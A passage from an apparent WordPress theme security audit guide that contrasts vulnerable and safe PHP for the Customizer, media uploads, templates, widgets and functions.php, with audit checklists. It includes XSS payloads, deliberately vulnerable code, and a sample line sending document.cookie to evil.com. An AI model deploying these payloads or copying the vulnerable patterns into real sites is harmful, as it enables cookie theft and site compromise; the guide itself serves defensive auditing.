// </style><script>alert('XSS')</script><style>
// Or: body { background: url('http://evil.com/steal-cookies.php?c=' + document.cookie); }
```

**Safe pattern:**
```php
// SAFE: Use wp_add_inline_style (escapes by default)
wp_add_inline_style( 'theme-style', wp_strip_all_tags( get_theme_mod( 'custom_css' ) ) );

// Or: Escape if outputting directly
echo '<style>' . esc_html( get_theme_mod( 'custom_css' ) ) . '</style>';
```

**3. Customizer Save Actions Without Nonce**

```php
// VULNERABLE: No nonce verification on customize_save
add_action( 'customize_save_after', function() {
    // No check_ajax_referer()!
    update_option( 'theme_setting', $_POST['value'] );
});
```

**Safe pattern:**
```php
add_action( 'customize_save_after', function() {
    // Customizer handles nonces, but verify user capability
    if ( ! current_user_can( 'edit_theme_options' ) ) {
        return;
    }

    $value = sanitize_text_field( $_POST['value'] );
    update_option( 'theme_setting', $value );
});
```

### Audit Checklist

- [ ] All `add_setting` calls have `sanitize_callback`
- [ ] Custom CSS validated (no `</style>` tags, no `javascript:`)
- [ ] `customize_save_*` actions check `current_user_can('edit_theme_options')`
- [ ] Theme mods output with proper escaping (`esc_html`, `esc_url`, etc.)

---

## Media Library Vulnerabilities (HIGH PRIORITY - NEW)

### Why This Matters

Media uploads can contain malicious code (SVG XSS, EXIF injection) and access controls are often overlooked.

### Attack Vectors

**1. SVG XSS**

```php
// VULNERABLE: Allowing SVG uploads without sanitization
// SVG files can contain <script> tags

// Uploaded SVG:
// <svg><script>alert('XSS')</script></svg>

// When viewed, executes JavaScript
```

**Safe pattern:**
```php
// SAFE: Disable SVG uploads unless absolutely necessary
add_filter( 'upload_mimes', function( $mimes ) {
    // Remove SVG support
    unset( $mimes['svg'] );
    unset( $mimes['svgz'] );
    return $mimes;
});

// Or: Sanitize SVG on upload
add_filter( 'wp_handle_upload_prefilter', function( $file ) {
    if ( $file['type'] === 'image/svg+xml' ) {
        $svg_content = file_get_contents( $file['tmp_name'] );

        // Strip <script>, <iframe>, event handlers
        $svg_content = preg_replace( '/<script.*?<\/script>/si', '', $svg_content );
        $svg_content = preg_replace( '/on\w+\s*=\s*["\'][^"\']*["\']/i', '', $svg_content );

        file_put_contents( $file['tmp_name'], $svg_content );
    }
    return $file;
});
```

**2. EXIF Metadata Injection (XSS)**

```php
// VULNERABLE: Displaying EXIF metadata without escaping
$attachment_id = $_GET['id'];
$meta = wp_get_attachment_metadata( $attachment_id );

// EXIF caption can contain XSS
echo $meta['image_meta']['caption']; // XSS if caption contains <script>
```

**Safe pattern:**
```php
$attachment_id = absint( $_GET['id'] );
$meta = wp_get_attachment_metadata( $attachment_id );

// Escape all EXIF fields
echo esc_html( $meta['image_meta']['caption'] );
echo esc_html( $meta['image_meta']['title'] );
echo esc_html( $meta['image_meta']['copyright'] );
```

**3. Media Library IDOR**

```php
// VULNERABLE: Accessing attachments without permission check
$attachment_id = $_GET['attachment_id'];
$url = wp_get_attachment_url( $attachment_id );

// No check if user can access this attachment
header( 'Location: ' . $url );
```

**Safe pattern:**
```php
$attachment_id = absint( $_GET['attachment_id'] );

// Check if user can view this attachment
$post = get_post( $attachment_id );
if ( ! $post || $post->post_type !== 'attachment' ) {
    wp_die( 'Invalid attachment' );
}

// Check if attachment is private
if ( $post->post_status === 'private' && ! current_user_can( 'read_post', $attachment_id ) ) {
    wp_die( 'Access denied' );
}

$url = wp_get_attachment_url( $attachment_id );
wp_safe_redirect( $url );
exit;
```

### Audit Checklist

- [ ] SVG uploads disabled or sanitized
- [ ] EXIF metadata escaped before display
- [ ] Attachment access verified (check post_status, current_user_can('read_post'))
- [ ] PDF uploads from untrusted users reviewed (can contain JavaScript)


---

## Theme-Specific Attack Surface

### Overview

Themes have a different attack surface than plugins. Themes primarily handle **presentation and output**, while plugins handle **logic and data processing**. This fundamental difference affects vulnerability patterns.

**Key Differences:**
- **Themes**: High risk of XSS (output-focused), lower risk of SQLi (shouldn't do queries)
- **Plugins**: Moderate risk across all categories
- **Custom Code**: Highest risk (often written by non-security-aware developers)

---

### Template File XSS (Primary Theme Vulnerability)

**Risk Level**: CRITICAL (most common theme vulnerability)

**Description**: Template files output dynamic data without proper escaping

**Vulnerable Patterns:**

```php
<!-- single.php - VULNERABLE -->
<h1><?php echo get_the_title(); ?></h1>
<!-- get_the_title() returns raw HTML, should use esc_html() -->

<div class="author">
    Posted by <?php echo get_the_author_meta( 'display_name' ); ?>
    <!-- VULNERABLE: User-controlled display name without escaping -->
</div>

<!-- comments.php - VULNERABLE -->
<div class="comment-text">
    <?php echo $comment->comment_content; ?>
    <!-- VULNERABLE: Should use get_comment_text() or wp_kses_post() -->
</div>

<!-- archive.php - VULNERABLE -->
<div class="description">
    <?php echo get_the_archive_description(); ?>
    <!-- VULNERABLE: Archive descriptions can contain user input -->
</div>
```

**Safe Patterns:**

```php
<!-- single.php - SAFE -->
<h1><?php echo esc_html( get_the_title() ); ?></h1>

<div class="author">
    Posted by <?php echo esc_html( get_the_author_meta( 'display_name' ) ); ?>
</div>

<!-- comments.php - SAFE -->
<div class="comment-text">
    <?php comment_text(); ?>
    <!-- WordPress function that escapes internally -->
</div>

<!-- archive.php - SAFE -->
<div class="description">
    <?php echo wp_kses_post( get_the_archive_description() ); ?>
    <!-- Allow safe HTML tags only -->
</div>
```

**Audit Checklist - Template Files:**
- [ ] All `echo` statements use escaping functions
- [ ] User-generated content (titles, comments, bios, meta) is escaped
- [ ] URL outputs use `esc_url()`
- [ ] Attribute outputs use `esc_attr()`
- [ ] HTML content uses `wp_kses_post()` or `wp_kses_allowed_html()`
- [ ] JavaScript outputs use `esc_js()` or `wp_json_encode()`

**Common False Positives:**
- WordPress template tags that escape internally: `the_title()`, `the_content()`, `comment_text()`
- Static HTML with no dynamic data
- Admin-only templates (still risky, but lower severity)

---

### Customizer CSS Injection

**Risk Level**: HIGH

**Description**: Custom CSS from Customizer injected into page without sanitization

**Vulnerable Patterns:**

```php
// functions.php - VULNERABLE
function my_theme_customizer_css() {
    $custom_css = get_theme_mod( 'custom_css' );
    echo '<style>' . $custom_css . '</style>';
    // VULNERABLE: User can inject closing </style> tag and add <script>
}
add_action( 'wp_head', 'my_theme_customizer_css' );

// Customizer setting without sanitization - VULNERABLE
$wp_customize->add_setting( 'header_color', array(
    'default'   => '#000000',
    // MISSING: 'sanitize_callback' => 'sanitize_hex_color'
) );
```

**Attack Vector:**

```css
/* User enters in Customizer: */
body { color: red; }
</style>
<script>alert('XSS')</script>
<style>

/* Result in HTML: */
<style>
body { color: red; }
</style>
<script>alert('XSS')</script>
<style>
</style>
```

**Safe Patterns:**

```php
// functions.php - SAFE (Method 1: Use wp_add_inline_style)
function my_theme_customizer_css() {
    $header_color = get_theme_mod( 'header_color', '#000000' );
    $custom_css = "
        .site-header {
            background-color: " . sanitize_hex_color( $header_color ) . ";
        }
    ";
    wp_add_inline_style( 'my-theme-style', $custom_css );
}
add_action( 'wp_enqueue_scripts', 'my_theme_customizer_css' );

// functions.php - SAFE (Method 2: Use wp_strip_all_tags)
function my_theme_customizer_css() {
    $custom_css = get_theme_mod( 'custom_css' );
    // Strip all HTML tags, leaving only CSS
    $custom_css = wp_strip_all_tags( $custom_css );
    echo '<style>' . esc_html( $custom_css ) . '</style>';
}

// Customizer setting with sanitization - SAFE
$wp_customize->add_setting( 'header_color', array(
    'default'           => '#000000',
    'sanitize_callback' => 'sanitize_hex_color',
) );

$wp_customize->add_setting( 'custom_css', array(
    'default'           => '',
    'sanitize_callback' => 'wp_strip_all_tags', // Or wp_kses_post
) );
```

**Audit Checklist - Customizer:**
- [ ] All `add_setting()` calls have `sanitize_callback`
- [ ] CSS outputs are sanitized (strip tags or allowlist properties)
- [ ] Color values use `sanitize_hex_color()` or `sanitize_hex_color_no_hash()`
- [ ] URLs use `esc_url_raw()`
- [ ] Use `wp_add_inline_style()` instead of direct `<style>` tags

**WordPress Functions for Customizer Sanitization:**
- `sanitize_hex_color()` - Validate hex color (#RRGGBB)
- `sanitize_hex_color_no_hash()` - Validate hex color (RRGGBB)
- `esc_url_raw()` - Sanitize URL for database storage
- `absint()` - Ensure positive integer
- `wp_kses_post()` - Allow safe HTML
- `wp_strip_all_tags()` - Remove all HTML tags

---

### Theme Options Injection

**Risk Level**: MEDIUM to HIGH

**Description**: Theme options stored and output without sanitization

**Vulnerable Patterns:**

```php
// Theme options page - VULNERABLE
if ( isset( $_POST['save_options'] ) ) {
    // VULNERABLE: No sanitization, no nonce check
    update_option( 'theme_footer_text', $_POST['footer_text'] );
}

// In footer.php - VULNERABLE
<footer>
    <?php echo get_option( 'theme_footer_text' ); ?>
    <!-- VULNERABLE: No escaping on output -->
</footer>
```

**Safe Patterns:**

```php
// Theme options page - SAFE
if ( isset( $_POST['save_options'] ) ) {
    check_admin_referer( 'save_theme_options' ); // Nonce check
    
    if ( ! current_user_can( 'edit_theme_options' ) ) {
        wp_die( 'Unauthorized' );
    }
    
    $footer_text = wp_kses_post( $_POST['footer_text'] ); // Sanitize input
    update_option( 'theme_footer_text', $footer_text );
}

// In footer.php - SAFE
<footer>
    <?php echo wp_kses_post( get_option( 'theme_footer_text', '' ) ); ?>
    <!-- Escape on output even though we sanitized on input (defense in depth) -->
</footer>
```

**Audit Checklist - Theme Options:**
- [ ] All option saves have nonce verification
- [ ] All option saves check `current_user_can( 'edit_theme_options' )`
- [ ] Input is sanitized on save (`sanitize_text_field()`, `wp_kses_post()`, etc.)
- [ ] Output is escaped on display (`esc_html()`, `wp_kses_post()`, etc.)
- [ ] No direct `$_POST` usage without sanitization

---

### Widget Rendering XSS

**Risk Level**: MEDIUM

**Description**: Custom widgets output user input without escaping

**Vulnerable Patterns:**

```php
// Custom widget - VULNERABLE
class My_Widget extends WP_Widget {
    public function widget( $args, $instance ) {
        echo $args['before_widget'];
        
        // VULNERABLE: Title not escaped
        echo '<h2>' . $instance['title'] . '</h2>';
        
        // VULNERABLE: Custom HTML field not sanitized
        echo $instance['custom_html'];
        
        echo $args['after_widget'];
    }
    
    public function update( $new_instance, $old_instance ) {
        // VULNERABLE: No sanitization
        $instance['title'] = $new_instance['title'];
        $instance['custom_html'] = $new_instance['custom_html'];
        return $instance;
    }
}
```

**Safe Patterns:**

```php
// Custom widget - SAFE
class My_Widget extends WP_Widget {
    public function widget( $args, $instance ) {
        echo $args['before_widget'];
        
        // SAFE: Title escaped
        if ( ! empty( $instance['title'] ) ) {
            echo $args['before_title'] . esc_html( $instance['title'] ) . $args['after_title'];
        }
        
        // SAFE: Custom HTML sanitized with allowed tags
        echo wp_kses_post( $instance['custom_html'] );
        
        echo $args['after_widget'];
    }
    
    public function update( $new_instance, $old_instance ) {
        $instance = array();
        
        // SAFE: Sanitize on save
        $instance['title'] = sanitize_text_field( $new_instance['title'] );
        $instance['custom_html'] = wp_kses_post( $new_instance['custom_html'] );
        
        return $instance;
    }
}
```

**Audit Checklist - Widgets:**
- [ ] `widget()` method escapes all output
- [ ] `update()` method sanitizes all input
- [ ] Widget titles use `sanitize_text_field()` on save, `esc_html()` on display
- [ ] Widget content uses `wp_kses_post()` for HTML or `sanitize_text_field()` for plain text
- [ ] Widget URLs use `esc_url_raw()` on save, `esc_url()` on display

---

### Child Theme Override Vulnerabilities

**Risk Level**: MEDIUM

**Description**: Child themes override parent templates with insecure code

**Common Pattern:**

```php
<!-- Parent theme: header.php - SAFE -->
<h1 class="site-title">
    <a href="<?php echo esc_url( home_url( '/' ) ); ?>">
        <?php echo esc_html( get_bloginfo( 'name' ) ); ?>
    </a>
</h1>

<!-- Child theme: header.php - VULNERABLE (copied without understanding) -->
<h1 class="site-title">
    <a href="<?php echo home_url( '/' ); ?>">
        <?php echo get_bloginfo( 'name' ); ?>
    </a>
</h1>
<!-- VULNERABLE: Removed esc_url() and esc_html() during copy -->
```

**Audit Approach for Child Themes:**

1. **Identify all parent template overrides:**
   ```bash
   diff -r parent-theme/ child-theme/
   ```

2. **For each override, check:**
   - Is it a complete copy or partial modification?
   - Did the child theme remove security functions?
   - Does the child theme add new user input handling?

3. **Common vulnerabilities in child themes:**
   - Removed escaping functions from parent code
   - Added new features without security considerations
   - Outdated copy of parent template (parent fixed XSS, child still vulnerable)

**Audit Checklist - Child Themes:**
- [ ] Compare all overridden templates with parent versions
- [ ] Verify child hasn't removed `esc_*()` functions from parent
- [ ] Check if child adds new user input handling
- [ ] Verify child template is up-to-date with parent security patches

---

### functions.php Security (Theme Entry Point)

**Risk Level**: HIGH (functions.php is equivalent to a plugin's main file)

**Description**: functions.php is where themes register hooks, shortcodes, and custom functionality

**Vulnerable Patterns:**

```php
// functions.php - VULNERABLE
// No checks, publicly accessible AJAX
add_action( 'wp_ajax_nopriv_save_settings', 'my_save_settings' );
function my_save_settings() {
    // VULNERABLE: No nonce, no capability check
    update_option( 'theme_setting', $_POST['value'] );
    wp_send_json_success();
}

// Custom shortcode - VULNERABLE
add_shortcode( 'user_data', 'show_user_data' );
function show_user_data( $atts ) {
    $user_id = $atts['id'];
    $user = get_userdata( $user_id );
    
    // VULNERABLE: Exposes any user's email (IDOR + info disclosure)
    return 'Email: ' . $user->user_email;
}
```

**Safe Patterns:**

```php
// functions.php - SAFE
// Authenticated AJAX only
add_action( 'wp_ajax_save_settings', 'my_save_settings' );
function my_save_settings() {
    check_ajax_referer( 'save-settings-nonce' );
    
    if ( ! current_user_can( 'edit_theme_options' ) ) {
        wp_send_json_error( 'Unauthorized' );
    }
    
    $value = sanitize_text_field( $_POST['value'] );
    update_option( 'theme_setting', $value );
    wp_send_json_success();
}

// Custom shortcode - SAFE
add_shortcode( 'user_data', 'show_user_data' );
function show_user_data( $atts ) {
    // Only show current user's data
    $user_id = get_current_user_id();
    
    if ( ! $user_id ) {
        return 'Please log in to view your data.';
    }
    
    $user = get_userdata( $user_id );
    
    // Safe: Only shows current user's email, properly escaped
    return 'Email: ' . esc_html( $user->user_email );
}
```

**Audit Checklist - functions.php:**
- [ ] No `wp_ajax_nopriv_*` hooks without nonce + rate limiting
- [ ] All `wp_ajax_*` hooks verify nonces and capabilities
- [ ] Shortcodes validate and escape all output
- [ ] No direct SQL queries (themes should use `WP_Query`, `get_posts()`)
- [ ] No REST API endpoints (themes shouldn't register REST routes)
- [ ] No admin menu pages (themes should use Customizer)

**Architectural Red Flags in Themes:**
- Theme registers REST API endpoints → Should be a plugin
- Theme creates custom database tables → Should be a plugin
- Theme adds admin menu pages → Should use Customizer or be a plugin
- Theme modifies post types/taxonomies → Should be a plugin

**Themes should:**
- Display content (templates)
- Register widget areas
- Enqueue styles and scripts
- Use Customizer for settings
- Use template tags and WP functions

**Themes should NOT:**
- Create custom post types (use a plugin)
- Add complex logic (use a plugin)
- Create database tables (use a plugin)
- Register REST endpoints (use a plugin)

---

## Theme vs Plugin Vulnerability Comparison

| Vulnerability Type | Themes | Plugins | Custom Code |
|-------------------|--------|---------|-------------|
| **XSS** | ⚠️ VERY HIGH (template output) | 🟡 MEDIUM | 🔴 HIGH (no structure) |
| **SQL Injection** | 🟢 LOW (shouldn't do SQL) | 🟡 MEDIUM | 🔴 HIGH (often uses raw queries) |
| **CSRF** | 🟡 MEDIUM (Customizer, widgets) | 🟡 MEDIUM | 🔴 HIGH (often no nonces) |
| **Auth Bypass** | 🟢 LOW (no custom auth) | 🟡 MEDIUM | 🟡 MEDIUM |
| **IDOR** | 🟢 LOW (display only) | 🟡 MEDIUM | 🟡 MEDIUM |
| **File Upload** | 🟢 LOW (no uploads) | 🟡 MEDIUM | 🟡 MEDIUM |
| **SSRF** | 🟢 LOW (no external calls) | 🟡 MEDIUM | 🟢 LOW |
| **CSS Injection** | ⚠️ HIGH (Customizer) | 🟢 LOW | 🟢 LOW |

**Severity Key:**
- 🔴 HIGH - Very common, prioritize
- 🟡 MEDIUM - Possible, check thoroughly
- 🟢 LOW - Rare, but still check
- ⚠️ VERY HIGH - Most common vulnerability for this code type

---

## Summary: Theme Audit Priority

**Phase 2 Focus Areas (when auditing themes):**

1. **Template files** - Check all `echo`, `<?php ?>` tags for escaping
2. **Customizer callbacks** - Verify sanitization on all settings
3. **Widget classes** - Check `widget()` and `update()` methods
4. **functions.php** - Audit like a plugin main file
5. **Child theme overrides** - Compare with parent for security regressions

**Common Theme False Positives:**
- No database queries (expected - themes shouldn't query DB directly)
- No nonces in template files (expected - templates don't process forms)
- No REST endpoints (expected - themes shouldn't have these)
- Direct output in templates (expected IF properly escaped)

**When to Flag Architectural Issues:**
- Theme registers custom post types → Recommend moving to plugin
- Theme creates database tables → Recommend moving to plugin
- Theme registers REST endpoints → Recommend moving to plugin
- Theme adds admin pages → Recommend using Customizer or plugin

This ensures themes stay focused on presentation while plugins handle logic and data, maintaining WordPress best practices and separation of concerns.
